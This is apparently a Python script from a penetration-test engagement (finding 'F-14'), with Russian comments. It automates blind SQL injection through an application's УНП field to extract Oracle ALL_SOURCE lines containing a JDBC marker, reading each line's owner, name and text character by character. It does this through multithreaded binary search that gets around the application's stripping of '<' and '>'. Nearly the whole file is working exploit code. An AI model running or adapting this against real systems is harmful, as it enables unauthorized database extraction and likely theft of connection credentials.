"""Поиск строк исходника с маркером JDBC и чтение их текста (F-14, пункт 1).

Канал прежний — слепой: условие подставляется в значение поля УНП, различие
ответов даёт один бит.

Адресация строки. Номер LINE сам по себе строку не определяет: строки с
одинаковым номером есть в десятках объектов, и скалярный подзапрос без
ROWNUM отдаёт произвольную из них (так был прочитан заголовок пакета
STANDARD вместо строки с маркером). Поэтому адрес всегда содержит сам
маркер: INSTR(TEXT,'<маркер>')!=0. Если маркер встречается в нескольких
строках, к адресу добавляется ROWNUM=1/2.

Форма пробы. Приложение вырезает «>» и «<» из условия, поэтому направление
задаёт только BETWEEN. Диапазонная форма помещается в лимит поля только
вместе с коротким адресом — тогда символ ищется двоичным поиском (9 запросов
на позицию). С длинным адресом (маркер + ROWNUM) диапазонная форма не
вмещается, и остаётся форма равенства: до 95 кандидатов на позицию, причём
неверный кандидат стоит одного дешёвого запроса, верный — одного дорогого.

Практика: маркер 'thin' встречается ровно в одной строке ALL_SOURCE, адрес
с ней занимает 57 знаков и диапазонная проба в лимит поля помещается.
"""
import json
import os
import sys
from concurrent.futures import ThreadPoolExecutor

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

import person_all as pa          # noqa: E402
import pass_pipeline as pp       # noqa: E402

WORKERS = int(os.environ.get('GRP_WORKERS', '20'))
BATCH = 20
LIMIT = pa.MAX_PAYLOAD - pp.OVERHEAD['or']
COMMON = [32, 9, 10, 13]
LETTERS = list(range(65, 91)) + list(range(97, 123))
DIGITS = list(range(48, 58))
PUNCT = [c for c in range(33, 127) if c not in COMMON + LETTERS + DIGITS]
CODE_ORDER = COMMON + LETTERS + DIGITS + PUNCT
DIGITS_FIRST = DIGITS


def log(msg):
    print(msg, flush=True)


def probe(cond, mode='or'):
    """Проба условия; длинные полезные нагрузки отбрасываются заранее."""
    if len(cond.encode('utf-8')) > LIMIT:
        log('  проба не помещается: %s' % cond[:70])
        return None
    try:
        return pa.oracle(cond, mode=mode)
    except Exception as exc:  # noqa: BLE001
        log('  исключение %s: %s' % (type(exc).__name__, str(exc)[:80]))
        return None


def fits(expr, pos):
    """Помещается ли диапазонная проба для позиции pos в лимит поля.

    Считаем по худшей границе — «BETWEEN 255 AND 255»: на позициях 100+ иначе
    последние шаги поиска выходят за лимит и читают пустоту.
    """
    cond = 'ASCII(SUBSTR(%s,%d))BETWEEN 255 AND 255' % (expr, pos)
    return len(cond.encode('utf-8')) <= LIMIT


def read_code_fast(expr, pos):
    """Код символа двоичным поиском по диапазонной форме; None — позиция пуста.

    Границы поиска — до трёх знаков, поэтому условие на позициях 100+ не
    помещается в лимит поля: тогда двоичный поиск невозможен и проба
    возвращает пустоту. Проверяем длину заранее и переходим к перебору
    равенством, который короче на 15 знаков.
    """
    worst = 'ASCII(SUBSTR(%s,%d))BETWEEN 255 AND 255' % (expr, pos)
    if len(worst.encode('utf-8')) > LIMIT:
        return None
    lo, hi = 1, 255
    while lo < hi:
        mid = (lo + hi) // 2
        if probe('ASCII(SUBSTR(%s,%d))BETWEEN %d AND %d' % (expr, pos, lo, mid)):
            hi = mid
        else:
            lo = mid + 1
    if not probe('ASCII(SUBSTR(%s,%d))=%d' % (expr, pos, lo)):
        return None
    return lo


def read_expr(expr, maxlen, order, label='', start_from=1):
    """Текст выражения посимвольно. Возвращает строку и карту кодов.

    Позиции читаются партиями по BATCH: как только партия подряд пуста, строка
    кончилась и дальше идти незачем. Без остановки каждая пустая позиция
    стоит полного перебора кандидатов (95 запросов), а хвост пустых позиций
    съедал время целиком.
    """
    chars = {}

    def read_position(pos):
        if fits(expr, pos):
            return pos, read_code_fast(expr, pos)
        base = 'ASCII(SUBSTR(%s,%d))=' % (expr, pos)
        for code in order:
            if probe(base + str(code)):
                return pos, code
        return pos, None

    with ThreadPoolExecutor(max_workers=WORKERS) as pool:
        for start in range(start_from, maxlen + 1, BATCH):
            block = list(range(start, min(start + BATCH, maxlen + 1)))
            got = 0
            for pos, code in pool.map(read_position, block):
                if code is not None:
                    chars[pos] = code
                    got += 1
            log('  %s позиции %d-%d: %d символов' % (label, block[0], block[-1], got))
            if got == 0:
                break
    text = ''.join(chr(chars[p]) for p in sorted(chars))
    return text, chars


def read_number(expr, maxlen=8):
    """Числовое значение выражения: цифры читаются первыми кандидатами."""
    text, _chars = read_expr(expr, maxlen, DIGITS_FIRST)
    log('  значение %r → %s' % (expr[:64], text))
    try:
        return int(text)
    except ValueError:
        return None


def addr(field, marker, rownum):
    """Адрес поля строки, содержащей маркер.

    При уникальном маркере адрес короткий и в него помещается диапазонная
    проба; при неоднозначном добавляется ROWNUM.
    """
    if rownum:
        return ("(SELECT %s FROM ALL_SOURCE WHERE INSTR(TEXT,'%s')!=0 AND ROWNUM=%d)"
                % (field, marker, rownum))
    return "(SELECT %s FROM ALL_SOURCE WHERE INSTR(TEXT,'%s')!=0)" % (field, marker)


def main():
    pp.patch_timeout()

    marker = sys.argv[1] if len(sys.argv) > 1 else 'jdbc'
    maxlen = int(sys.argv[2]) if len(sys.argv) > 2 else 100
    tag = marker.lower().replace('_', '')

    count_expr = "(SELECT COUNT(*) FROM ALL_SOURCE WHERE INSTR(TEXT,'%s')!=0)" % marker
    count = read_number(count_expr, 8)
    log('строк с маркером %s: %s' % (marker, count))
    if not count:
        log('маркер не найден — нечего читать')
        return
    unique = count == 1

    path = os.path.join(pa.ROOT, 'data', 'grp', 'lines_%s.json' % tag)
    rows = []
    if os.path.exists(path):
        with open(path, encoding='utf-8') as fh:
            rows = json.load(fh).get('lines') or []

    def store():
        state = {'marker': marker, 'count': count, 'unique': unique, 'lines': rows}
        with open(path, 'w', encoding='utf-8') as fh:
            json.dump(state, fh, ensure_ascii=False, indent=1)
        log('записано: %s' % path)

    for rownum in range(1, count + 1):
        rownum_arg = 0 if unique else rownum
        if unique:
            log('маркер уникален — адрес без ROWNUM')
        if any(r.get('rownum') == rownum and r.get('text') for r in rows):
            log('строка ROWNUM=%d уже прочитана — пропускаю' % rownum)
            continue
        log('строка ROWNUM=%d' % rownum)
        row = next((r for r in rows if r.get('rownum') == rownum), None)
        if row is None:
            row = {'rownum': rownum, 'line': None, 'name': '', 'owner': '',
                   'text': '', 'length': 0}
            rows.append(row)
            store()
        if not row.get('line'):
            row['line'] = read_number(addr('LINE', marker, rownum_arg), 6)
            store()
        if not row.get('name'):
            row['name'], _c = read_expr(addr('NAME', marker, rownum_arg), 30, CODE_ORDER, 'имя')
            store()
        if not row.get('owner'):
            row['owner'], _c = read_expr(addr('OWNER', marker, rownum_arg), 30, CODE_ORDER, 'владелец')
            store()
        log('  %s.%s, строка %s' % (row['owner'], row['name'], row['line']))
        text, chars = read_expr(addr('TEXT', marker, rownum_arg), maxlen, CODE_ORDER, 'текст')
        log('  текст (%d символов): %r' % (len(chars), text))
        row['text'] = text
        row['length'] = len(chars)
        store()
    store()


if __name__ == '__main__':
    main()
